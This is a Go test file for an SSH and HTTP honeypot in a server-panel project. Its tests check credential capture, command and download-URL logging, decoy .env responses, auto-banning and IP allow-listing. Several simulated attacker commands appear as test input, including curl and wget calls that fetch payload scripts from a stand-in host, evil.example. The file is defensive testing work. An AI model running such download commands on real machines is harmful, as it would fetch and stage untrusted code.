package honeypot

import (
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"zjpanel/backend/internal/agentproto"
)

func freePort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	return ln.Addr().(*net.TCPAddr).Port
}

func waitEvent(t *testing.T, ch <-chan agentproto.Event, kind string) agentproto.Event {
	t.Helper()
	deadline := time.After(8 * time.Second)
	for {
		select {
		case ev := <-ch:
			if ev.Kind == kind {
				return ev
			}
		case <-deadline:
			t.Fatalf("等待事件超时: %s", kind)
		}
	}
}

func httpGet(t *testing.T, port int, realIP string) string {
	t.Helper()
	req, err := http.NewRequest(http.MethodGet, fmt.Sprintf("http://127.0.0.1:%d/.env", port), nil)
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("X-Real-IP", realIP)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func TestEngineSSHCaptureCommandsAndDownloadURLs(t *testing.T) {
	events := make(chan agentproto.Event, 32)
	policy := agentproto.DefaultHoneypotPolicy()
	policy.Enabled = true
	policy.SSHPort = freePort(t)
	policy.HTTPDecoy = false
	eng := New(Config{Policy: policy, StateDir: t.TempDir(), Emit: func(ev agentproto.Event) { events <- ev }})
	defer eng.Close()

	cfg := &ssh.ClientConfig{
		User: "root", Auth: []ssh.AuthMethod{ssh.Password("s3cret")},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(), Timeout: 5 * time.Second,
	}
	client, err := ssh.Dial("tcp", net.JoinHostPort("127.0.0.1", fmt.Sprint(policy.SSHPort)), cfg)
	if err != nil {
		t.Fatal(err)
	}
	login := waitEvent(t, events, "hp_ssh_login")
	if login.Evidence["password"] != "s3cret" {
		t.Fatalf("未捕获口令: %#v", login.Evidence)
	}
	tmp := t.TempDir() + "/should-not-exist"
	for _, cmd := range []string{"whoami", "curl -fsSL http://evil.example/payload.sh -o /tmp/x", "wget http://evil.example/next.sh", "touch " + tmp} {
		s, err := client.NewSession()
		if err != nil {
			t.Fatal(err)
		}
		if _, err := s.CombinedOutput(cmd); err != nil {
			t.Fatalf("%s 执行失败: %v", cmd, err)
		}
		_ = s.Close()
	}
	_ = client.Close()
	session := waitEvent(t, events, "hp_ssh_session")
	cmds, _ := session.Evidence["commands"].([]string)
	if len(cmds) < 4 {
		t.Fatalf("命令取证不足: %#v", session.Evidence)
	}
	downloads, _ := session.Evidence["downloads"].([]string)
	if len(downloads) != 2 || !strings.Contains(strings.Join(downloads, " "), "http://evil.example/payload.sh") {
		t.Fatalf("下载 URL 取证错误: %#v", session.Evidence)
	}
	if _, err := os.Stat(tmp); !os.IsNotExist(err) {
		t.Fatalf("蜜罐执行了真实命令: %s", tmp)
	}
}

func TestEngineHTTPDecoyObserveAndAutoBan(t *testing.T) {
	var bans atomic.Int64
	policy := agentproto.DefaultHoneypotPolicy()
	policy.Enabled = true
	policy.SSHPort = freePort(t)
	policy.HTTPDecoy = true
	policy.HTTPPort = freePort(t)
	policy.AutoBan = true
	policy.BanThreshold = 3
	policy.BanSeconds = 60
	events := make(chan agentproto.Event, 32)
	eng := New(Config{Policy: policy, HTTPBind: "127.0.0.1", StateDir: t.TempDir(), Emit: func(ev agentproto.Event) { events <- ev }, Ban: func(ip string, seconds int) (bool, string, error) {
		bans.Add(1)
		return true, "banned", nil
	}})
	defer eng.Close()

	var body string
	for i := 0; i < 3; i++ {
		body = httpGet(t, policy.HTTPPort, "203.0.113.10")
	}
	if !strings.Contains(body, "APP_ENV=prod") {
		t.Fatalf("HTTP 诱饵响应异常: %s", body)
	}
	if bans.Load() != 1 {
		t.Fatalf("自动封禁次数错误: %d", bans.Load())
	}
	if eng.Status().Bans != 1 {
		t.Fatalf("状态封禁计数错误: %d", eng.Status().Bans)
	}
	for i := 0; i < 6; i++ {
		httpGet(t, policy.HTTPPort, "127.0.0.1")
	}
	if bans.Load() != 1 {
		t.Fatalf("回环地址不应自动封禁: %d", bans.Load())
	}
}

func TestEngineDefaultObserveOnly(t *testing.T) {
	p := agentproto.DefaultHoneypotPolicy()
	if p.AutoBan {
		t.Fatal("默认必须只观察，不能自动封禁")
	}
	if !strings.Contains(RenderNginxLocations(18089, true), "zjp_waf_preread") {
		t.Fatal("Edge WAF 场景应注入 WAF 绕过指令")
	}
	if strings.Contains(RenderNginxLocations(18089, false), "access_by_lua") {
		t.Fatal("无 Edge WAF 时不应注入 lua 指令")
	}
}

func TestProtectedSources(t *testing.T) {
	now := time.Now()
	ex := []agentproto.Exception{{IP: "203.0.113.8", Until: now.Add(time.Hour)}}
	for _, ip := range []string{"127.0.0.1", "10.1.2.3", "203.0.113.8"} {
		if !Protected(ip, []string{"198.51.100.0/24"}, false, ex, now) {
			t.Fatalf("应受保护: %s", ip)
		}
	}
	if !Protected("198.51.100.5", []string{"198.51.100.0/24"}, false, ex, now) {
		t.Fatal("白名单 CIDR 应受保护")
	}
	if Protected("8.8.8.8", nil, false, nil, now) {
		t.Fatal("公网地址不应受保护")
	}
}
